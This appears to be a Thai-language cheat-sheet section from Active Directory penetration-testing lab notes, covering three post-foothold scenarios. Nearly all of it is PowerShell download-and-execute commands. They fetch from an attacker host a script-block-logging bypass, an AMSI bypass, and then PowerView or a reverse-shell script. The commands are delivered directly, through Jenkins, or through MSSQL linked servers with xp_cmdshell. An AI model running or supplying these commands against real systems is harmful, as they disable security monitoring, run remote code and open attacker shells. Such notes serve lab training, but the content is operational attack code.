### 📋 สถานการณ์ที่ใช้จริงในแล็บ

#### สถานการณ์ที่ 1: มี PowerShell session ปกติในมือ

ใช้เมื่อ: ได้ shell บนเครื่องเหยื่อแล้ว และอยากรัน PowerView หรือ tool อื่นๆ

**รันทีเดียวเลย**
```powershell
powershell -c "iex (iwr http://172.16.100.68/sbloggingbypass.txt -UseBasicParsing);iex (iwr http://172.16.100.68/Amsi-Byp.txt -UseBasicParsing);iex (iwr http://172.16.100.68/PowerView.ps1 -UseBasicParsing)"
```

**รันทีละตัว**
```powershell
# ขั้นที่ 1: ปิดกล้องก่อน
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/sbloggingbypass.txt')

# ขั้นที่ 2: ทำให้ยามตาบอด
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/Amsi-Byp.txt')

# ขั้นที่ 3: รัน tool ที่ต้องการได้เลย
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/PowerView.ps1')
```

#### สถานการณ์ที่ 2: ยิงจาก Jenkins (CI/CD abuse)

ใช้เมื่อ: ได้ reverse shell ผ่าน Jenkins ซึ่งเป็น environment ที่ควบคุมได้ยาก

```powershell
# รวมทุกอย่างในบรรทัดเดียว ใส่ใน download-execute cradle
iex (iwr -UseBasicParsing http://172.16.100.X/sbloggingbypass.txt)
iex (iwr -UseBasicParsing http://172.16.100.X/Amsi-Byp.txt)
iex (iwr -UseBasicParsing http://172.16.100.X/Invoke-PowerShellTcpEx.ps1)
```

#### สถานการณ์ที่ 3: ยิงผ่าน MSSQL Link (SQL Server abuse)

ใช้เมื่อ: exploit SQL Server linked servers แล้วอยากได้ reverse shell กลับมา

```powershell
Get-SQLServerLinkCrawl -Instance dcorp-mssql -Query 'exec master..xp_cmdshell 
''powershell -c "iex (iwr -UseBasicParsing http://172.16.100.x/sbloggingbypass.txt);
iex (iwr -UseBasicParsing http://172.16.100.x/Amsi-Byp.txt);
iex (iwr -UseBasicParsing http://172.16.100.x/Invoke-PowerShellTcpEx.ps1)"''' 
-QueryTarget eu-sqlx
```

---
